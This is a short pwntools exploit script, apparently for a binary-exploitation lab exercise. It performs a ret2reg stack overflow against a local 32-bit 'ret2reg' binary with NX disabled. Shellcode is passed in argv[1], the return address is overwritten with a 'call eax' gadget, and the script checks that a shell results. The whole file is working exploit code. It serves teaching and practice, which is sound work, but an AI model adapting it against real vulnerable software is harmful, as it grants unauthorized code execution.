#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 实验2A ret2reg —— shellcode 通过 argv[1] 传入，程序 strcpy 到栈上并最终通过 call eax 跳转
# 保护：No PIE / NX 关闭（GNU_STACK=RWE，栈可执行）/ 无 canary
# 漏洞：vuln(argv[1]) 中 strcpy([ebp-0x208], argv[1]) 无长度检查，溢出偏移 0x20c
# 利用：argv[1] = shellcode + padding + p32(call_eax)
#       vuln 中 strcpy 返回后 eax = strcpy 的目标缓冲区地址（即 shellcode 起始处），
#       返回地址被覆盖为 _init 中的 "call eax" gadget，直接执行栈上 shellcode。
# 原脚本 argv 首元素是别人机器上的 "/root/lzh/.../ret2reg"，这里改成用本目录相对路径 ./ret2reg。
from pwn import *
import os, sys, time

context(log_level='info', arch='i386', os='linux')
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))
NAME = 'ret2reg'

OFFSET = 0x20c        # strcpy 目标 [ebp-0x208] 到保存的返回地址偏移 = 0x208 + 4
CALL_EAX = 0x0804901d  # .init 中 "call eax"（gmon_start 检查）
SHELL_CMD = b'id; echo PWNED; pwd; exit'

def main():
    log.info('target   = %s', os.path.join(BIN, NAME))
    log.info('offset   = %#x (%d)', OFFSET, OFFSET)
    log.info('call eax = %#x', CALL_EAX)

    sc = asm(shellcraft.sh())
    log.info('shellcode (%d bytes) = %s', len(sc), enhex(sc))
    assert b'\x00' not in sc, 'argv 不能包含 NUL，shellcode 必须无空字节'
    payload = sc + b'a' * (OFFSET - len(sc)) + p32(CALL_EAX)
    assert b'\x00' not in payload, 'argv 不能包含 NUL'
    log.info('argv[1] len = %d，末尾返回地址 = %#x', len(payload), CALL_EAX)

    io = process(['./' + NAME, payload], cwd=BIN)
    time.sleep(0.3)
    io.sendline(SHELL_CMD)
    out = io.recvall(timeout=3)
    sys.stdout.write(out.decode(errors='replace'))
    ok = b'PWNED' in out
    log.success('ret2reg 通过 call eax 执行 argv[1] 中 shellcode 拿到 shell：%s', ok)
    io.close()
    return 0 if ok else 1

if __name__ == '__main__':
    sys.exit(main())
